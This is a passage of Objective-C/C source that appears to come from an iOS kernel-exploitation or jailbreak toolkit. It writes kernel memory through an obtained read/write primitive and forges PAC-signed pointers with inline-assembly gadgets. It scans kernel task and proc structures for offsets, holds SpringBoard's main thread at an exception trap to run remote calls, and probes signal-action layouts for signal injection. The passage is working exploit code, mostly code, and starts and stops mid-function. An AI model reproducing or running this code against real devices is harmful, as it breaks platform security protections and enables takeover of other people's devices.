                @"%@ worker write at 0x%016llx failed: %@",
                label, address,
                workerError.localizedDescription ?: @"unknown"]);
    } else {
        int status = krw_kwritebuf(address, &value, sizeof(value));
        wrote = status == KRWStatusOK;
        if (!wrote && error) *error = RCError(status,
            [NSString stringWithFormat:
                @"%@ write at 0x%016llx failed: %@",
                label, address,
                krw_last_error().length ? krw_last_error() : @"unknown"]);
    }
    if (!wrote) return NO;
    uint64_t readback = 0;
    if (!RCRead(address, &readback, sizeof(readback), error,
                [label stringByAppendingString:@" readback"])) return NO;
    if (readback != value) {
        if (error) *error = RCError(96, [NSString stringWithFormat:
            @"%@ readback mismatch expected=0x%016llx got=0x%016llx",
            label, value, readback]);
        return NO;
    }
    return YES;
}

static BOOL RCExceptionIsInjectedGuard(const RCDuoExceptionMessage *message,
                                       uint64_t guardCode) {
    if (!message || message->exception != EXC_GUARD ||
        message->codeCount < 1) return NO;
    uint64_t observed = message->code[0];
    return observed == guardCode ||
        ((observed >> 61) == GUARD_TYPE_MACH_PORT &&
         (observed & UINT64_C(0xffffffff)) == UINT64_C(0xf503));
}

__attribute__((naked, noinline))
static void RCDuoPACPairGadget(void) {
    __asm__ volatile(
        ".long 0xdac10230\n" /* pacia x16, x17 */
        ".long 0xdac102b4\n" /* pacia x20, x21 */
        "str x16, [x22]\n"
        "str x20, [x22, #8]\n"
        ".long 0xaa1003e0\n" /* mov x0, x16 */
        "ret\n");
}

__attribute__((naked, noinline))
static void RCDuoPACReturnTrap(void) {
    __asm__ volatile(
        "mov x9, #0x401\n"
        "ldr x9, [x9]\n"
        "brk #0\n");
}

static uint64_t RCLocalPACIA(uint64_t value, uint64_t modifier) {
    uint64_t result = value & kDuoUserVAMask;
    __asm__ volatile(
        "mov x16, %[value]\n"
        "mov x17, %[modifier]\n"
        ".long 0xdac10230\n"
        "mov %[value], x16\n"
        : [value] "+r"(result)
        : [modifier] "r"(modifier)
        : "x16", "x17");
    return result;
}

static BOOL RCDyldSlideForAddress(const void *address, intptr_t *slideOut) {
    if (!address || !slideOut) return NO;
    Dl_info info = {0};
    if (dladdr(address, &info) == 0 || !info.dli_fbase) return NO;
    uint32_t imageCount = _dyld_image_count();
    for (uint32_t index = 0; index < imageCount; ++index) {
        if ((const void *)_dyld_get_image_header(index) == info.dli_fbase) {
            *slideOut = _dyld_get_image_vmaddr_slide(index);
            return YES;
        }
    }
    return NO;
}

/*
 * A13 / 24B156 caches the shared-region slide in the task at an offset this
 * generation's working RemoteCall record does not publish.  Discover it once
 * from the app's own dyld slide (the same value SpringBoard caches): scan the
 * task struct for that 32-bit value and install the offset in the A13 table.
 * The self task is live and the read session is open; the scan is bounded.
 */
static void RCDiscoverA13TaskSharedSlideOffset(uint64_t selfTask,
                                               uint64_t targetTask,
                                               krw_log_block_t logger) {
    KRWDuoRemoteCallTarget slideScanTarget = KRWDuoRemoteCallCurrentTarget();
    if ((slideScanTarget != KRWDuoRemoteCallTarget24B156A13 &&
         slideScanTarget != KRWDuoRemoteCallTarget24B156A17) ||
        TerminusResolvedTaskSharedSlideOffset != 0 ||
        !RCIsKernelPointer(selfTask) || !RCIsKernelPointer(targetTask)) {
        return;
    }
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    intptr_t dyldSlide = 0;
    if (!getpidSymbol || !RCDyldSlideForAddress(getpidSymbol, &dyldSlide) ||
        dyldSlide <= 0 || (uint64_t)dyldSlide > UINT32_MAX) {
        RCLog(logger, @"RC DUO A13 SHARED_SLIDE scan_unavailable");
        return;
    }
    uint32_t expected = (uint32_t)dyldSlide;
    for (uint64_t off = 0x500; off < 0x700; off += 4) {
        uint32_t selfValue = 0, targetValue = 0;
        NSError *scanError = nil;
        if (!RCRead32(selfTask + off, &selfValue, &scanError,
                      @"A13 shared-slide self scan")) {
            break;
        }
        if (!RCRead32(targetTask + off, &targetValue, &scanError,
                      @"A13 shared-slide target scan")) {
            break;
        }
        if (selfValue == expected || targetValue == expected) {
            TerminusResolvedTaskSharedSlideOffset = (uint32_t)off;
            (void)KRWDuoRemoteCallOffsetsForCurrentTarget();
            RCLog(logger,
                  @"RC DUO A13 SHARED_SLIDE offset=0x%x self=0x%x target=0x%x expected=0x%x",
                  (unsigned)off, selfValue, targetValue, expected);
            return;
        }
    }
    RCLog(logger,
          @"RC DUO A13 SHARED_SLIDE not_found expected=0x%x selfTask=0x%016llx targetTask=0x%016llx",
          expected, (unsigned long long)selfTask,
          (unsigned long long)targetTask);
}

static BOOL RCReadProcessIdentity(pid_t pid, RCDuoProcBSDInfo *identity,
                                  int *queryError) {
    if (!identity) return NO;
    memset(identity, 0, sizeof(*identity));
    errno = 0;
    int copied = proc_pidinfo(pid, RCProcPIDTBSDInfo, 0, identity,
                              (int)sizeof(*identity));
    if (queryError) *queryError = errno;
    return copied == (int)sizeof(*identity) && identity->pid == (uint32_t)pid;
}

static NSString *RCProcessIdentityName(const RCDuoProcBSDInfo *identity) {
    if (!identity) return @"";
    char name[sizeof(identity->name) + 1] = {0};
    memcpy(name, identity->name, sizeof(identity->name));
    if (!name[0]) {
        memcpy(name, identity->command, sizeof(identity->command));
    }
    return [NSString stringWithUTF8String:name] ?: @"";
}

static BOOL RCProcessIdentityIsLiveNamed(
    const RCDuoProcBSDInfo *identity,
    const RCDuoProcBSDInfo *expected,
    const char *expectedName) {
    NSString *wanted = (expectedName && expectedName[0])
        ? [NSString stringWithUTF8String:expectedName] : @"SpringBoard";
    if (!identity || identity->status == SZOMB ||
        (identity->flags & RCProcFlagInExit) != 0 ||
        ![RCProcessIdentityName(identity) isEqualToString:wanted]) {
        return NO;
    }
    return !expected ||
        (identity->pid == expected->pid &&
         identity->startSeconds == expected->startSeconds &&
         identity->startMicroseconds == expected->startMicroseconds);
}

static BOOL RCProcessIdentityIsLiveSpringBoard(
    const RCDuoProcBSDInfo *identity,
    const RCDuoProcBSDInfo *expected) {
    return RCProcessIdentityIsLiveNamed(identity, expected, "SpringBoard");
}

static BOOL RCVerifyLiveSpringBoardIdentity(
    pid_t pid, const RCDuoProcBSDInfo *expected,
    NSError **error, NSString *label) {
    RCDuoProcBSDInfo current = {0};
    int queryError = 0;
    if (RCReadProcessIdentity(pid, &current, &queryError)) {
        if (RCProcessIdentityIsLiveSpringBoard(&current, expected))
            return YES;
        if (error) *error = RCError(210, [NSString stringWithFormat:
            @"%@ process identity changed for pid %d",
            label, pid]);
        return NO;
    }
    /* A sandboxed app may be denied PROC_PIDTBSDINFO for SpringBoard.
     * kill(pid, 0) still distinguishes the original live PID (EPERM) from
     * a PID that exited (ESRCH), without touching a potentially stale kernel
     * allocation.  PID reuse cannot occur during this bounded call window. */
    errno = 0;
    int existence = kill(pid, 0);
    int existenceError = errno;
    if (existence == 0 || existenceError == EPERM) return YES;
    if (error) *error = RCError(210, [NSString stringWithFormat:
        @"%@ process identity changed for pid %d (proc_pidinfo=%d kill=%d)",
        label, pid, queryError, existenceError]);
    return NO;
}

/*
 * State of the SpringBoard main thread this process holds at the 0x401 return
 * trap. Only the thread running RCRunDuoRemoteCall touches it, except
 * gRCDuoTargetLoss, which other threads read.
 *
 * iOS kills SpringBoard when its main thread misses the watchdog check-in for
 * 60 seconds. The general session therefore lets the main run loop run for a
 * few seconds once the thread has been held for RCDuoHoldBudgetSeconds, checks
 * that the main queue ran something in that time, and gives the thread back for
 * good at RCDuoHoldLimitSeconds if it did not. On 2026-12-27 22:58 two breaks
 * passed without a check-in and SpringBoard was killed.
 */
enum {
    RCDuoHoldBudgetSeconds = 12,
    RCDuoHoldReleaseSeconds = 3,
    RCDuoHoldReleaseTries = 3,
    RCDuoHoldLimitSeconds = 45,
    /* Longer than the watchdog: by then a stuck SpringBoard is being killed. */
    RCDuoReturnWaitLimitSeconds = 75,
    RCDuoReturnWaitSliceMs = 250,
};
static pid_t gRCDuoHeldPID;
static char gRCDuoHeldProcessName[32] = "SpringBoard";
static RCDuoProcBSDInfo gRCDuoHeldIdentity;
static BOOL gRCDuoHeldIdentityKnown;
static int gRCDuoHeldKillBaseline;
static uint64_t gRCDuoHeldSinceNs;
static BOOL gRCDuoHoldLimitActive;
static _Atomic int gRCDuoTargetLoss = KRWDuoSessionLossNone;

static double RCDuoHeldSeconds(void) {
    if (!gRCDuoHeldSinceNs) return 0;
    return (double)(clock_gettime_nsec_np(CLOCK_UPTIME_RAW) -
                    gRCDuoHeldSinceNs) / 1e9;
}

static int RCDuoProbePID(pid_t pid) {
    errno = 0;
    return kill(pid, 0) == 0 ? 0 : errno;
}

static void RCDuoTargetTrackBegin(pid_t pid, const char *processName) {
    int queryError = 0;
    atomic_store(&gRCDuoTargetLoss, KRWDuoSessionLossNone);
    gRCDuoHeldSinceNs = 0;
    gRCDuoHoldLimitActive = NO;
    gRCDuoHeldPID = pid;
    strlcpy(gRCDuoHeldProcessName,
            (processName && processName[0]) ? processName : "SpringBoard",
            sizeof(gRCDuoHeldProcessName));
    gRCDuoHeldIdentityKnown =
        RCReadProcessIdentity(pid, &gRCDuoHeldIdentity, &queryError) &&
        RCProcessIdentityIsLiveNamed(&gRCDuoHeldIdentity, NULL,
                                     gRCDuoHeldProcessName);
    gRCDuoHeldKillBaseline = RCDuoProbePID(pid);
}

/*
 * YES once the process that owns the held thread has exited. Its thread and
 * task are freed then, so nothing may be written to them any more. The answer
 * is latched: a later process can reuse the PID.
 */
static BOOL RCDuoTargetGone(void) {
    if (atomic_load(&gRCDuoTargetLoss) == KRWDuoSessionLossRestarted)
        return YES;
    if (gRCDuoHeldPID <= 1) return NO;
    BOOL gone = NO;
    RCDuoProcBSDInfo current = {0};
    if (gRCDuoHeldIdentityKnown &&
        RCReadProcessIdentity(gRCDuoHeldPID, &current, NULL)) {
        gone = !RCProcessIdentityIsLiveNamed(&current,
                                             &gRCDuoHeldIdentity,
                                             gRCDuoHeldProcessName);
    } else {
        /* kill() reports success for any zombie, even one this process may
         * not signal, so a live EPERM turning into 0 is an exit as well. */
        int probe = RCDuoProbePID(gRCDuoHeldPID);
        gone = probe == ESRCH ||
            (probe == 0 && gRCDuoHeldKillBaseline == EPERM);
    }
    if (gone) atomic_store(&gRCDuoTargetLoss, KRWDuoSessionLossRestarted);
    return gone;
}

static BOOL RCDuoTargetCheck(krw_log_block_t logger, NSError **error,
                             NSString *label) {
    if (!RCDuoTargetGone()) return YES;
    RCLog(logger, @"RC DUO TARGET_GONE phase=%@ target=%s pid=%d held_s=%.1f",
          label, gRCDuoHeldProcessName, (int)gRCDuoHeldPID, RCDuoHeldSeconds());
    if (error) *error = RCError(230, [NSString stringWithFormat:
        @"%@: %s (pid %d) is no longer running", label,
        gRCDuoHeldProcessName, (int)gRCDuoHeldPID]);
    return NO;
}

/* Wait for the dispatched call to trap back, but not for a dead SpringBoard. */
static BOOL RCDuoWaitReturn(mach_port_t port, RCDuoExceptionMessage *message,
                            krw_log_block_t logger, NSError **error,
                            NSString *label) {
    const uint64_t start = clock_gettime_nsec_np(CLOCK_UPTIME_RAW);
    for (;;) {
        memset(message, 0, sizeof(*message));
        kern_return_t kr = mach_msg(&message->head,
            MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, sizeof(*message), port,
            RCDuoReturnWaitSliceMs, MACH_PORT_NULL);
        if (kr == KERN_SUCCESS) return YES;
        if (kr != MACH_RCV_TIMED_OUT) {
            if (error) *error = RCError(31, [NSString stringWithFormat:
                @"%@ exception wait failed: 0x%x", label, kr]);
            return NO;
        }
        if (!RCDuoTargetCheck(logger, error, label)) return NO;
        if (clock_gettime_nsec_np(CLOCK_UPTIME_RAW) - start >
                (uint64_t)RCDuoReturnWaitLimitSeconds * NSEC_PER_SEC) {
            atomic_store(&gRCDuoTargetLoss, KRWDuoSessionLossNoReturn);
            if (error) *error = RCError(231, [NSString stringWithFormat:
                @"%@ did not return within %d seconds", label,
                RCDuoReturnWaitLimitSeconds]);
            return NO;
        }
    }
}

static void RCLogAddressMetadata(krw_log_block_t logger, NSString *label,
                                 const void *address) {
    Dl_info info = {0};
    intptr_t slide = 0;
    BOOL described = address && dladdr(address, &info) != 0;
    BOOL hasSlide = described && RCDyldSlideForAddress(address, &slide);
    uint64_t value = (uint64_t)(uintptr_t)address & kDuoUserVAMask;
    uint64_t base = (uint64_t)(uintptr_t)info.dli_fbase & kDuoUserVAMask;
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS %@=0x%016llx image=%s base=0x%016llx image_offset=0x%llx symbol=%s symbol_offset=0x%llx slide=%@0x%llx",
        label, value, described && info.dli_fname ? info.dli_fname : "none",
        base, described && value >= base ? value - base : 0,
        described && info.dli_sname ? info.dli_sname : "none",
        described && info.dli_saddr &&
            value >= ((uint64_t)(uintptr_t)info.dli_saddr & kDuoUserVAMask) ?
            value - ((uint64_t)(uintptr_t)info.dli_saddr & kDuoUserVAMask) : 0,
        hasSlide ? @"" : @"unresolved/", (uint64_t)slide);
}

static _Atomic unsigned gRCDuoSignalProbeCount;
static _Atomic unsigned gRCDuoSignalInjectionCount;

typedef struct {
    _Atomic int phase;
    _Atomic mach_port_t threadPort;
    BOOL blockSignal;
} RCDuoSignalInjectionContext;

static void RCDuoSignalProbeHandler(int signalNumber) {
    (void)signalNumber;
    atomic_fetch_add_explicit(&gRCDuoSignalProbeCount, 1,
                              memory_order_relaxed);
}

static void RCDuoSignalInjectionHandler(int signalNumber) {
    (void)signalNumber;
    atomic_fetch_add_explicit(&gRCDuoSignalInjectionCount, 1,
                              memory_order_relaxed);
}

static void *RCDuoSignalInjectionThread(void *rawContext) {
    RCDuoSignalInjectionContext *context = rawContext;
    sigset_t set;
    sigemptyset(&set);
    sigaddset(&set, SIGUSR1);
    (void)pthread_sigmask(context->blockSignal ? SIG_BLOCK : SIG_UNBLOCK,
                          &set, NULL);
    atomic_store_explicit(&context->threadPort, mach_thread_self(),
                          memory_order_release);
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    while (atomic_load_explicit(&context->phase,
                                memory_order_acquire) == 1) {
        __asm__ volatile("yield");
    }
    return NULL;
}

static BOOL RCWaitSignalInjectionThread(RCDuoSignalInjectionContext *context,
                                        NSError **error,
                                        NSString *label) {
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&context->phase,
                                 memory_order_acquire) == 1 &&
            MACH_PORT_VALID(atomic_load_explicit(&context->threadPort,
                                                  memory_order_acquire))) {
            return YES;
        }
        usleep(10000);
    }
    if (error) *error = RCError(128, [NSString stringWithFormat:
        @"%@ did not publish its thread port", label]);
    return NO;
}

static BOOL RCReadSignalProbeSnapshot(uint64_t proc, void *snapshot,
                                      size_t size, NSError **error,
                                      NSString *label) {
    uint8_t *bytes = snapshot;
    for (size_t offset = 0; offset < size; offset += 16) {
        size_t chunk = MIN((size_t)16, size - offset);
        if (!RCRead(proc + offset, bytes + offset, chunk, error,
                    [NSString stringWithFormat:@"%@ +0x%zx", label,
                                               offset])) return NO;
    }
    return YES;
}

BOOL krw_duo_signal_layout_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(122,
            @"signal layout probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalProbeDumpSize = 0x600,
        RCSignalProbeFirstOffset = 0x80,
        RCSignalProbeLastOffset = 0x300,
    };
    const int firstSignal = SIGUSR1;
    const int secondSignal = SIGUSR2;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    uint8_t before[RCSignalProbeDumpSize] = {0};
    uint8_t installed[RCSignalProbeDumpSize] = {0};
    uint8_t restored[RCSignalProbeDumpSize] = {0};
    uint8_t target[RCSignalProbeDumpSize] = {0};
    uint64_t selfProc = 0, targetProc = 0;
    uint32_t sigactsOffset = UINT32_MAX;
    struct sigaction oldFirst = {0}, oldSecond = {0};
    BOOL firstInstalled = NO, secondInstalled = NO;
    BOOL sessionOpen = NO, passed = NO;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal layout bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
        goto cleanup;
    }
    sessionOpen = YES;

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError) ||
        !RCReadSignalProbeSnapshot(selfProc, before, sizeof(before),
                                   &operationError,
                                   @"signal layout self snapshot")) {
        goto cleanup;
    }
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"signal layout target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"signal layout target was not SpringBoard");
        goto cleanup;
    }

    struct sigaction action = {0};
    action.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&action.sa_mask);
    if (sigaction(firstSignal, &action, &oldFirst) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"temporary SIGUSR1 action failed: %s", strerror(errno)]);
        goto cleanup;
    }
    firstInstalled = YES;
    if (sigaction(secondSignal, &action, &oldSecond) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"temporary SIGUSR2 action failed: %s", strerror(errno)]);
        goto cleanup;
    }
    secondInstalled = YES;
    if (!RCReadSignalProbeSnapshot(selfProc, installed, sizeof(installed),
                                   &operationError,
                                   @"signal layout installed snapshot")) {
        goto cleanup;
    }

    if (sigaction(secondSignal, &oldSecond, NULL) != 0 ||
        sigaction(firstSignal, &oldFirst, NULL) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"temporary signal-action restore failed: %s", strerror(errno)]);
        goto cleanup;
    }
    secondInstalled = NO;
    firstInstalled = NO;
    if (!RCReadSignalProbeSnapshot(selfProc, restored, sizeof(restored),
                                   &operationError,
                                   @"signal layout restored snapshot") ||
        !RCReadSignalProbeSnapshot(targetProc, target, sizeof(target),
                                   &operationError,
                                   @"signal layout target snapshot")) {
        goto cleanup;
    }

    for (uint32_t offset = RCSignalProbeFirstOffset;
         offset <= RCSignalProbeLastOffset; offset += 8) {
        uint32_t firstAction = offset + firstSignal * sizeof(uint64_t);
        uint32_t secondAction = offset + secondSignal * sizeof(uint64_t);
        uint32_t firstTramp = firstAction + 32 * sizeof(uint64_t);
        uint32_t secondTramp = secondAction + 32 * sizeof(uint64_t);
        if (secondTramp + sizeof(uint64_t) > sizeof(installed)) break;
        uint64_t beforeFirst = 0, beforeSecond = 0;
        uint64_t beforeFirstTramp = 0, beforeSecondTramp = 0;
        uint64_t afterFirst = 0, afterSecond = 0;
        uint64_t afterFirstTramp = 0, afterSecondTramp = 0;
        uint64_t restoredFirst = 0, restoredSecond = 0;
        uint64_t restoredFirstTramp = 0, restoredSecondTramp = 0;
        memcpy(&beforeFirst, before + firstAction, sizeof(beforeFirst));
        memcpy(&beforeSecond, before + secondAction, sizeof(beforeSecond));
        memcpy(&afterFirst, installed + firstAction, sizeof(afterFirst));
        memcpy(&afterSecond, installed + secondAction, sizeof(afterSecond));
        memcpy(&afterFirstTramp, installed + firstTramp,
               sizeof(afterFirstTramp));
        memcpy(&afterSecondTramp, installed + secondTramp,
               sizeof(afterSecondTramp));
        memcpy(&beforeFirstTramp, before + firstTramp,
               sizeof(beforeFirstTramp));
        memcpy(&beforeSecondTramp, before + secondTramp,
               sizeof(beforeSecondTramp));
        memcpy(&restoredFirst, restored + firstAction,
               sizeof(restoredFirst));
        memcpy(&restoredSecond, restored + secondAction,
               sizeof(restoredSecond));
        memcpy(&restoredFirstTramp, restored + firstTramp,
               sizeof(restoredFirstTramp));
        memcpy(&restoredSecondTramp, restored + secondTramp,
               sizeof(restoredSecondTramp));
        if (afterFirst == 0 || afterFirstTramp == 0 ||
            afterFirst != afterSecond ||
            afterFirstTramp != afterSecondTramp ||
            afterFirst == beforeFirst || afterSecond == beforeSecond ||
            restoredFirst != beforeFirst || restoredSecond != beforeSecond) {
            continue;
        }
        RCLog(logger,
            @"RC DUO SIGNAL_LAYOUT candidate=0x%x handler=0x%016llx trampoline=0x%016llx restored_trampoline=0x%016llx/0x%016llx previous_trampoline=0x%016llx/0x%016llx",
            offset, afterFirst, afterFirstTramp, restoredFirstTramp,
            restoredSecondTramp, beforeFirstTramp, beforeSecondTramp);
        if (sigactsOffset != UINT32_MAX) {
            operationError = RCError(123,
                @"signal layout discovery was ambiguous");
            goto cleanup;
        }
        sigactsOffset = offset;
    }
    if (sigactsOffset == UINT32_MAX) {
        unsigned changes = 0;
        for (uint32_t offset = 0; offset + 8 <= sizeof(installed) &&
             changes < 24; offset += 8) {
            uint64_t beforeValue = 0, installedValue = 0, restoredValue = 0;
            memcpy(&beforeValue, before + offset, sizeof(beforeValue));
            memcpy(&installedValue, installed + offset,
                   sizeof(installedValue));
            memcpy(&restoredValue, restored + offset,
                   sizeof(restoredValue));
            if (beforeValue == installedValue) continue;
            RCLog(logger,
                @"RC DUO SIGNAL_LAYOUT diff=0x%x before=0x%016llx installed=0x%016llx restored=0x%016llx",
                offset, beforeValue, installedValue, restoredValue);
            ++changes;
        }
        operationError = RCError(124,
            @"signal layout discovery found no exact restored action pair");
        goto cleanup;
    }

    uint32_t firstActionOffset = sigactsOffset +
        firstSignal * sizeof(uint64_t);
    uint32_t firstTrampOffset = firstActionOffset +
        32 * sizeof(uint64_t);
    uint64_t storedHandler = 0, storedTrampoline = 0;
    memcpy(&storedHandler, installed + firstActionOffset,
           sizeof(storedHandler));
    memcpy(&storedTrampoline, installed + firstTrampOffset,
           sizeof(storedTrampoline));
    uint64_t canonicalHandler =
        (uint64_t)(uintptr_t)RCDuoSignalProbeHandler & kDuoUserVAMask;
    uint64_t locallySignedHandler = RCLocalPACIA(canonicalHandler, 0);
    BOOL handlerCanonical = storedHandler == canonicalHandler;
    BOOL handlerPAC = storedHandler == locallySignedHandler;
    if (!handlerCanonical && !handlerPAC) {
        operationError = RCError(125, [NSString stringWithFormat:
            @"signal handler storage signature mismatch stored=0x%016llx canonical=0x%016llx pacia0=0x%016llx",
            storedHandler, canonicalHandler, locallySignedHandler]);
        goto cleanup;
    }
    uint64_t canonicalTrampoline = storedTrampoline & kDuoUserVAMask;
    if (canonicalTrampoline == 0 || canonicalTrampoline >= kDuoUserVAMask) {
        operationError = RCError(126,
            @"signal trampoline was not a canonical user address");
        goto cleanup;
    }

    uint32_t targetIgnore = 0, targetCatch = 0;
    memcpy(&targetIgnore, target + 0x54c, sizeof(targetIgnore));
    memcpy(&targetCatch, target + 0x550, sizeof(targetCatch));
    uint64_t targetFirstAction = 0, targetSecondAction = 0;
    uint64_t targetFirstTramp = 0, targetSecondTramp = 0;
    memcpy(&targetFirstAction, target + firstActionOffset,
           sizeof(targetFirstAction));
    memcpy(&targetSecondAction,
           target + sigactsOffset + secondSignal * sizeof(uint64_t),
           sizeof(targetSecondAction));
    memcpy(&targetFirstTramp, target + firstTrampOffset,
           sizeof(targetFirstTramp));
    memcpy(&targetSecondTramp,
           target + sigactsOffset + 32 * sizeof(uint64_t) +
               secondSignal * sizeof(uint64_t),
           sizeof(targetSecondTramp));

    errno = 0;
    int killResult = kill(targetPID, 0);
    int killError = errno;
    RCLog(logger,
        @"RC DUO SIGNAL_LAYOUT pass=1 pid=%d self_proc=0x%016llx target_proc=0x%016llx sigacts=0x%x handler_mode=%@ handler=0x%016llx trampoline=0x%016llx kill0=%d errno=%d",
        targetPID, selfProc, targetProc, sigactsOffset,
        handlerPAC ? @"pacia0" : @"canonical", storedHandler,
        canonicalTrampoline, killResult, killError);
    RCLog(logger,
        @"RC DUO SIGNAL_LAYOUT target_ignore=0x%08x target_catch=0x%08x usr1_action=0x%016llx usr1_tramp=0x%016llx usr2_action=0x%016llx usr2_tramp=0x%016llx",
        targetIgnore, targetCatch, targetFirstAction, targetFirstTramp,
        targetSecondAction, targetSecondTramp);
    passed = killResult == 0;
    if (!passed) operationError = RCError(killError,
        [NSString stringWithFormat:
            @"SpringBoard signal permission check failed: %s",
            strerror(killError)]);

cleanup:
    if (secondInstalled) (void)sigaction(secondSignal, &oldSecond, NULL);
    if (firstInstalled) (void)sigaction(firstSignal, &oldFirst, NULL);
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                [NSString stringWithFormat:
                    @"signal layout bulk cleanup failed: %@",
                    krw_last_error().length ? krw_last_error() : @"unknown"]);
        }
    }
    if (!passed && error) *error = operationError ?: RCError(127,
        @"signal layout probe failed");
    return passed;
}

#if 0
/* Retained only as a record of the rejected broad-scan experiment.  Reading
 * thread+0x500 through a fixed 0x800 range crosses the per-allocation kernel
 * pointer-tag boundary on 24A94425 and must never be executed. */
BOOL RCRejectedBroadSignalInjectionProbe(krw_log_block_t logger,
                                         NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(129,
            @"signal injection probe requires exact Duo KRW");
        return NO;
    }
    enum {
        RCSignalScanStart = 0x500,
        RCSignalScanSize = 0x800,
        RCASTBSD = 0x80,
    };
    const uint32_t signalBit = UINT32_C(1) << (SIGUSR1 - 1);
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    struct sigaction oldAction = {0};
    BOOL actionInstalled = NO, sessionOpen = NO, passed = NO;
    pthread_t discoveryPthread = NULL, deliveryPthread = NULL;
    RCDuoSignalInjectionContext discovery = {0}, delivery = {0};
    mach_port_t discoveryMach = MACH_PORT_NULL;
    mach_port_t deliveryMach = MACH_PORT_NULL;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t discoveryThread = 0, deliveryThread = 0;
    uint8_t before[RCSignalScanSize] = {0};
    uint8_t pending[RCSignalScanSize] = {0};
    uint32_t siglistCombinedOffset = UINT32_MAX;
    BOOL discoveryCreated = NO, deliveryCreated = NO;

    struct sigaction action = {0};
    action.sa_handler = RCDuoSignalInjectionHandler;
    sigemptyset(&action.sa_mask);
    if (sigaction(SIGUSR1, &action, &oldAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"signal injection sigaction failed: %s", strerror(errno)]);
        goto cleanup;
    }
    actionInstalled = YES;
    atomic_store_explicit(&gRCDuoSignalInjectionCount, 0,
                          memory_order_relaxed);

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal injection bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
        goto cleanup;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;

    discovery.blockSignal = YES;
    int createResult = pthread_create(&discoveryPthread, NULL,
        RCDuoSignalInjectionThread, &discovery);
    if (createResult != 0 || !discoveryPthread) {
        operationError = RCError(createResult,
            @"signal-offset discovery pthread_create failed");
        goto cleanup;
    }
    discoveryCreated = YES;
    if (!RCWaitSignalInjectionThread(&discovery, &operationError,
                                     @"signal-offset discovery thread")) {
        goto cleanup;
    }
    discoveryMach = atomic_load_explicit(&discovery.threadPort,
                                         memory_order_acquire);
    if (!RCResolvePortKobject(selfTask, discoveryMach, &discoveryThread,
                              &operationError) ||
        !RCReadSignalProbeSnapshot(discoveryThread + RCSignalScanStart,
                                   before, sizeof(before), &operationError,
                                   @"signal-offset before")) {
        goto cleanup;
    }
    int killResult = pthread_kill(discoveryPthread, SIGUSR1);
    if (killResult != 0) {
        operationError = RCError(killResult,
            @"blocked pthread_kill discovery failed");
        goto cleanup;
    }
    usleep(50000);
    if (!RCReadSignalProbeSnapshot(discoveryThread + RCSignalScanStart,
                                   pending, sizeof(pending), &operationError,
                                   @"signal-offset pending")) {
        goto cleanup;
    }
    unsigned candidates = 0;
    for (uint32_t offset = 0; offset + sizeof(uint32_t) <= sizeof(before);
         offset += sizeof(uint32_t)) {
        uint32_t oldValue = 0, newValue = 0;
        memcpy(&oldValue, before + offset, sizeof(oldValue));
        memcpy(&newValue, pending + offset, sizeof(newValue));
        if ((oldValue & signalBit) == 0 &&
            newValue == (oldValue | signalBit)) {
            siglistCombinedOffset = RCSignalScanStart + offset;
            ++candidates;
            RCLog(logger,
                @"RC DUO SIGNAL_INJECT siglist_candidate=0x%x before=0x%08x pending=0x%08x",
                siglistCombinedOffset, oldValue, newValue);
        }
    }
    if (candidates != 1) {
        operationError = RCError(130, [NSString stringWithFormat:
            @"signal-offset discovery found %u exact candidates", candidates]);
        goto cleanup;
    }

    atomic_store_explicit(&discovery.phase, 2, memory_order_release);
    pthread_join(discoveryPthread, NULL);
    discoveryCreated = NO;
    discoveryPthread = NULL;
    if (MACH_PORT_VALID(discoveryMach)) {
        mach_port_deallocate(mach_task_self(), discoveryMach);
        discoveryMach = MACH_PORT_NULL;
    }

    delivery.blockSignal = NO;
    createResult = pthread_create(&deliveryPthread, NULL,
        RCDuoSignalInjectionThread, &delivery);
    if (createResult != 0 || !deliveryPthread) {
        operationError = RCError(createResult,
            @"signal-delivery pthread_create failed");
        goto cleanup;
    }
    deliveryCreated = YES;
    if (!RCWaitSignalInjectionThread(&delivery, &operationError,
                                     @"signal-delivery thread")) {
        goto cleanup;
    }
    deliveryMach = atomic_load_explicit(&delivery.threadPort,
                                        memory_order_acquire);
